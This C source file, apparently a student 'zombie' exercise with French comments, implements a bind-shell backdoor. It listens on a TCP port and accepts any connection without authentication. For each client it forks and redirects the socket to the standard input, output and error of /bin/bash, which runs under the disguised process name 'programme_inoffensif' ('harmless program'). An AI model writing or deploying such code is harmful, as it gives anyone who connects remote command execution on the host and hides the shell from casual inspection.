#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/wait.h>

#include "../LIBS/UTILS/utils.h"
#include "../LIBS/SOCKET/configuration.h"
#include "../LIBS/SOCKET/socket.h"
#include "zombie.h"

void handler (int signal) {
    // PERMET D'ATTENDRE N'IMPORTE QUEL FILS 
    swaitpid(-1, NULL, 0);
}

int main (int argc, char* argv[]) {

    int PORT = SERVER_PORT;

    if (argc == 2){
        PORT = atoi(argv[1]);
    }

    int FdSocket = createServerSocket(PORT);

    ssigaction(SIGCHLD, handler);

    while (1) {

        int FdClient = saccept(FdSocket);

        printf("Client %d Connectée.\n", FdClient);

        int Pid = sfork();

        if(Pid == 0){
            // FILS 
            sclose(FdSocket);

            sdup2(FdClient, STDIN_FILENO);
            sdup2(FdClient, STDOUT_FILENO);
            sdup2(FdClient, STDERR_FILENO);


            sexecl("/bin/bash", "programme_inoffensif", NULL);
        }
        sclose(FdClient);

    }
}